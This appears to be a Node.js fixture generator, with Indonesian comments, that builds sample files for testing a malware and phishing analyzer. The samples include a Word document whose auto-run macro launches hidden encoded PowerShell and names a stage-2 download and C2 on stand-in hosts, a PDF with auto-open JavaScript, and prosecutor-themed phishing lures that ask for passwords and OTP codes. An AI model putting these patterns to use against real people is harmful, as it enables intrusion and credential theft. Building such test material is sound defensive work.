// npm run bahan-uji  -> membuat file bahan pengujian di folder bahan-uji/.
// Semua IOC memakai domain .example dan IP dokumentasi (RFC 5737). Makro di .docm TIDAK berfungsi
// (container VBA dummy tanpa struktur proyek lengkap) tetapi kodenya nyata dan terbaca analyzer.
// eicar_dummy.com adalah file uji anti-malware standar: antivirus Windows biasanya langsung mengarantinanya.
import fs from "node:fs";
import path from "node:path";
import { writeZip } from "../server/analysis/zip.js";
import { compressLiteral } from "../server/analysis/ovba.js";
import { eicarString } from "../server/analysis/binary.js";
import { makePdf } from "../shared/pdf.js";

const OUT = path.resolve("bahan-uji");
const DOM = "kejaksaan-sipp-verifikasi.example", IP = "203.0.113.47";
fs.mkdirSync(OUT, { recursive: true });
const write = (name, data) => { fs.writeFileSync(path.join(OUT, name), data); console.log("  " + name); };

// ---------- 1. Dokumen Word ber-makro (.docm) ----------
const VBA = [
  'Attribute VB_Name = "ThisDocument"',
  "Sub AutoOpen()",
  "  Dim s As String",
  '  s = "powershell -nop -w hidden -enc JABjAD0ATgBlAHcALQBPAGIAagBlAGMAdAAgAE4AZQB0AC4AVwBlAGIAQwBsAGkAZQBuAHQA"',
  '  CreateObject("WScript.Shell").Run s, 0',
  `  ' stage2: http://${DOM}/stage2.ps1`,
  `  ' fallback C2: ${IP}`,
  "End Sub", ""
].join("\r\n");
const vbaBin = Buffer.concat([Buffer.from("d0cf11e0a1b11ae1", "hex"), Buffer.alloc(504), compressLiteral(VBA), Buffer.alloc(64)]);
const para = t => `<w:p><w:r><w:t xml:space="preserve">${t.replace(/&/g, "&amp;").replace(/</g, "&lt;")}</w:t></w:r></w:p>`;
const docm = writeZip([
  { name: "[Content_Types].xml", data: `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/><Default Extension="bin" ContentType="application/vnd.ms-office.vbaProject"/><Override PartName="/word/document.xml" ContentType="application/vnd.ms-word.document.macroEnabled.main+xml"/><Override PartName="/docProps/core.xml" ContentType="application/vnd.openxmlformats-package.core-properties+xml"/></Types>` },
  { name: "_rels/.rels", data: `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/><Relationship Id="rId2" Type="http://schemas.openxmlformats.org/package/2006/relationships/metadata/core-properties" Target="docProps/core.xml"/></Relationships>` },
  { name: "word/document.xml", data: `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body>${[
    "SURAT PANGGILAN", "Nomor: B-1127/L.4.10/Fd.1/11/2026", "",
    "Kepada Yth. Saudara/i Pegawai,",
    "Sehubungan dengan pemeriksaan perkara, Saudara/i diminta hadir sebagai saksi.",
    `Verifikasi identitas melalui tautan http://${DOM}/login dalam 2 JAM.`,
    "Klik Enable Content untuk menampilkan isi lengkap surat."
  ].map(para).join("")}</w:body></w:document>` },
  { name: "word/_rels/document.xml.rels", data: `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.microsoft.com/office/2006/relationships/vbaProject" Target="vbaProject.bin"/><Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="http://${DOM}/login" TargetMode="External"/></Relationships>` },
  { name: "word/vbaProject.bin", data: vbaBin },
  { name: "docProps/core.xml", data: `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<cp:coreProperties xmlns:cp="http://schemas.openxmlformats.org/package/2006/metadata/core-properties" xmlns:dc="http://purl.org/dc/elements/1.1/" xmlns:dcterms="http://purl.org/dc/terms/"><dc:creator>admin-pc</dc:creator><cp:lastModifiedBy>user</cp:lastModifiedBy><dcterms:created>2026-11-21T03:12:00Z</dcterms:created></cp:coreProperties>` }
]);

// ---------- 2. PDF ber-JavaScript (/OpenAction) ----------
function pdfWithJs() {
  const lines = ["UNDANGAN RAPAT", "", "Rapat koordinasi penanganan perkara, Senin pukul 09.00.", `Konfirmasi kehadiran: http://${DOM}/rsvp`];
  const content = "BT /F1 12 Tf 14 TL 60 780 Td\n" + lines.map(l => `(${l}) '`).join("\n") + "\nET";
  const js = `app.launchURL\\("http://${DOM}/rsvp?id=" + this.info.Title, true\\);`;
  const objs = [
    "<< /Type /Catalog /Pages 2 0 R /OpenAction 5 0 R >>",
    "<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
    "<< /Type /Page /Parent 2 0 R /MediaBox [0 0 595 842] /Resources << /Font << /F1 6 0 R >> >> /Contents 4 0 R /Annots [7 0 R] >>",
    `<< /Length ${content.length} >>\nstream\n${content}\nendstream`,
    `<< /Type /Action /S /JavaScript /JS (${js}) >>`,
    "<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>",
    `<< /Type /Annot /Subtype /Link /Rect [60 700 400 715] /A << /S /URI /URI (http://${DOM}/rsvp) >> >>`
  ];
  let out = "%PDF-1.6\n";
  const offs = objs.map((o, i) => { const at = out.length; out += `${i + 1} 0 obj\n${o}\nendobj\n`; return at; });
  const x = out.length;
  out += `xref\n0 ${objs.length + 1}\n0000000000 65535 f \n` + offs.map(o => String(o).padStart(10, "0") + " 00000 n \n").join("");
  return out + `trailer\n<< /Size ${objs.length + 1} /Root 1 0 R >>\nstartxref\n${x}\n%%EOF`;
}

// ---------- 3. Email phishing (.eml) dengan lampiran .docm ----------
const b64 = docm.toString("base64").replace(/.{76}/g, "$&\r\n");
const eml = [
  `Return-Path: <bounce@mailer.203-0-113-47.example>`,
  `Received: from mail-relay.203-0-113-47.example ([${IP}]) by mx.biro-arsip.example; Mon, 23 Nov 2026 10:57:03 +0700`,
  `Authentication-Results: mx.biro-arsip.example; spf=fail (sender IP ${IP}) smtp.mailfrom=${DOM}; dkim=none; dmarc=fail header.from=${DOM}`,
  `From: "Layanan Saksi Kejaksaan" <layanan-saksi@${DOM}>`,
  `Reply-To: <bounce@mailer.203-0-113-47.example>`,
  `To: pegawai@biro-arsip.example`,
  `Subject: [URGENT] Surat Panggilan Saksi - verifikasi 2 JAM`,
  `Date: Mon, 23 Nov 2026 10:57:01 +0700`,
  `Message-ID: <8841.17@mailer.203-0-113-47.example>`,
  `X-Mailer: PHPMailer 5.2 (bulk)`,
  `MIME-Version: 1.0`,
  `Content-Type: multipart/mixed; boundary="b1"`, "",
  "--b1", "Content-Type: text/plain; charset=utf-8", "",
  "Yth. Bapak/Ibu,", "",
  "Anda dipanggil sebagai saksi. Buka lampiran dan verifikasi dalam 2 JAM atau dikenakan sanksi panggilan paksa.",
  `Login: http://${DOM}/login lalu masukkan NIP, password, dan kode OTP.`, "",
  "--b1",
  `Content-Type: application/vnd.ms-word.document.macroEnabled.12; name="surat_panggilan_kejari.docm"`,
  `Content-Disposition: attachment; filename="surat_panggilan_kejari.docm"`,
  "Content-Transfer-Encoding: base64", "", b64, "--b1--", ""
].join("\r\n");

// ---------- 4. Alert Wazuh (NDJSON) dari Hardware-Guard + Sysmon ----------
const agent = { id: "007", name: "WKS-ARS-07", ip: "10.20.4.31" };
const alerts = [
  { timestamp: "2026-11-23T11:02:08.100+0700", rule: { id: "100210", level: 3, description: "Hardware-Guard: perangkat HID terdaftar di whitelist", groups: ["usb", "hwguard"] }, agent,
    data: { hwguard: { vid: "046D", pid: "C52B", device: "Logitech Unifying Receiver", cps: 6, whitelisted: true } } },
  { timestamp: "2026-11-23T11:02:10.512+0700", rule: { id: "100210", level: 12, description: "Hardware-Guard: keyboard HID baru di luar whitelist mengetik sangat cepat", groups: ["usb", "hwguard"] }, agent,
    data: { hwguard: { vid: "2341", pid: "8036", device: "Arduino Leonardo (HID keyboard)", cps: 1100, whitelisted: false } } },
  { timestamp: "2026-11-23T11:02:13.004+0700", rule: { id: "100211", level: 13, description: "Sysmon EID 1: PowerShell ter-encode dengan jendela tersembunyi", groups: ["sysmon", "windows"] }, agent,
    data: { win: { system: { eventID: "1" }, eventdata: { image: "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", parentImage: "C:\\Windows\\explorer.exe",
      commandLine: "powershell.exe -nop -w hidden -enc JABjAD0ATgBlAHcALQBPAGIAagBlAGMAdAAgAE4AZQB0AC4AVwBlAGIAQwBsAGkAZQBuAHQA" } } } },
  { timestamp: "2026-11-23T11:02:16.220+0700", rule: { id: "100213", level: 10, description: "Sysmon EID 22: query DNS dari PowerShell", groups: ["sysmon", "windows"] }, agent,
    data: { win: { system: { eventID: "22" }, eventdata: { image: "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", queryName: DOM } } } },
  { timestamp: "2026-11-23T11:02:17.031+0700", rule: { id: "100212", level: 10, description: "Sysmon EID 3: koneksi keluar PowerShell ke IP eksternal", groups: ["sysmon", "windows"] }, agent,
    data: { win: { system: { eventID: "3" }, eventdata: { image: "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", sourceIp: "10.20.4.31", destinationIp: IP, destinationPort: "443" } } } },
  { timestamp: "2026-11-23T11:05:40.000+0700", rule: { id: "60106", level: 3, description: "Windows logon success", groups: ["windows", "authentication_success"] }, agent, data: {} }
];

console.log("Membuat bahan uji di", OUT);
write("surat_panggilan_kejari.docm", docm);
write("undangan_rapat_kejari.pdf", Buffer.from(pdfWithJs(), "latin1"));
write("laporan_q3.pdf", Buffer.from(makePdf({ title: "LAPORAN KUARTAL III", body: "Ringkasan kinerja arsip digital kuartal III.\nJumlah berkas terdigitalisasi: 12.430\nTingkat ketersediaan layanan: 99,2%\nRincian lengkap: https://arsip.biro-arsip.example/q3" }), "latin1"));
write("phishing_surat_panggilan.eml", eml);
write("pesan_whatsapp.txt", `Dari: +62 812-5550-0142\n\nYTH. BAPAK/IBU, Anda dipanggil sebagai saksi. Buka lampiran dan verifikasi dalam 2 JAM atau dikenakan sanksi.\nLogin: http://${DOM}/login — masukkan NIP, password, dan KODE OTP.\n`);
write("wazuh_alerts_WKS-ARS-07.json", alerts.map(a => JSON.stringify(a)).join("\n") + "\n");
write("ioc_tambahan.txt", `${DOM}\n${IP}\ncdn-statistik-lokal.example\n`);
try { write("eicar_dummy.com", eicarString()); }
catch (e) { console.log("  eicar_dummy.com tidak dapat ditulis (kemungkinan diblokir antivirus):", e.code || e.message); }
